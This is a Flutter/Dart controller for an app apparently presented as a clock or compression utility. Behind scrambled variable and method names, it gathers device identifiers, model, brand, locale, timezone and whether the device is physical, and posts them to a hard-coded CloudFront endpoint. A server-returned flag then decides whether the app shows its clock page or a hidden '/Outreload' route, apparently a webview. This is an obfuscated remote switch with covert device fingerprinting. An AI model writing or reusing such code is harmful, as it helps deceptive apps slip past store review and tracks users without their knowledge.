import 'dart:io';

import 'package:device_info_plus/device_info_plus.dart';
import 'package:dio/dio.dart';
import 'package:flutter_inappwebview/flutter_inappwebview.dart';
import 'package:flutter_timezone/flutter_timezone.dart';
import 'package:get/get.dart';
import 'package:package_info_plus/package_info_plus.dart';


class CompresslySystemLogic extends GetxController {

  var aomwyxzf = RxBool(false);
  var bxygalshm = RxBool(true);
  var zamcfdli = RxString("");
  var uxkow = RxBool(false);
  var hnrivg = RxBool(true);
  final efpnoyhamg = Dio();


  InAppWebViewController? webViewController;

  @override
  void onInit() {
    super.onInit();
    detskiu();
  }


  Future<void> detskiu() async {
    uxkow.value = true;
    hnrivg.value = true;
    bxygalshm.value = false;

    efpnoyhamg.post("https://d1yn5x4jeu1e50.cloudfront.net/TPZCN4?no_check",data: await spncvbj()).then((value) {
      var gkoabhzx = value.data["gkoabhzx"] as String;
      var arzsxlk = value.data["arzsxlk"] as bool;
      if (arzsxlk) {
        zamcfdli.value = gkoabhzx;
        hznwyfu();
      } else {
        syevxajf();
      }
    }).catchError((e) {
      bxygalshm.value = true;
      hnrivg.value = true;
      uxkow.value = false;
    });
  }

  Future<Map<String, dynamic>> spncvbj() async {
    final DeviceInfoPlugin icyavnt = DeviceInfoPlugin();
    PackageInfo ehiskm_eirhzjgw = await PackageInfo.fromPlatform();
    final String currentTimeZone = await FlutterTimezone.getLocalTimezone();
    var spvwrf = Platform.localeName;
    var vphfw = currentTimeZone;

    var jhkzq = ehiskm_eirhzjgw.packageName;
    var gyspil = ehiskm_eirhzjgw.version;
    var pjgktm = ehiskm_eirhzjgw.buildNumber;

    var klso = ehiskm_eirhzjgw.appName;
    var dtmhcz = "";
    var gmieduc  = "";
    var qyvfnh = "";
    var ybkgnpwr = "";
    var lrsghv = "";
    var ofhd = "";
    var mwfl = "";


    var pstlrxd = "";
    var feabjdsv = false;

    if (GetPlatform.isAndroid) {
      pstlrxd = "android";
      var mwokrv = await icyavnt.androidInfo;

      qyvfnh = mwokrv.brand;

      dtmhcz  = mwokrv.model;
      gmieduc = mwokrv.id;

      feabjdsv = mwokrv.isPhysicalDevice;
    }

    if (GetPlatform.isIOS) {
      pstlrxd = "ios";
      var yncijlfex = await icyavnt.iosInfo;
      qyvfnh = yncijlfex.name;
      dtmhcz = yncijlfex.model;

      gmieduc = yncijlfex.identifierForVendor ?? "";
      feabjdsv  = yncijlfex.isPhysicalDevice;
    }

    var res = {
      "klso": klso,
      "pjgktm": pjgktm,
      "lrsghv" : lrsghv,
      "jhkzq": jhkzq,
      "dtmhcz": dtmhcz,
      "vphfw": vphfw,
      "qyvfnh": qyvfnh,
      "gmieduc": gmieduc,
      "spvwrf": spvwrf,
      "pstlrxd": pstlrxd,
      "gyspil": gyspil,
      "feabjdsv": feabjdsv,
      "ybkgnpwr" : ybkgnpwr,
      "ofhd" : ofhd,
      "mwfl" : mwfl,

    };
    return res;
  }

  Future<void> syevxajf() async {
    Get.offNamed("/ClockMainPage");
  }

  Future<void> hznwyfu() async {
    Get.offNamed("/Outreload");
  }

}
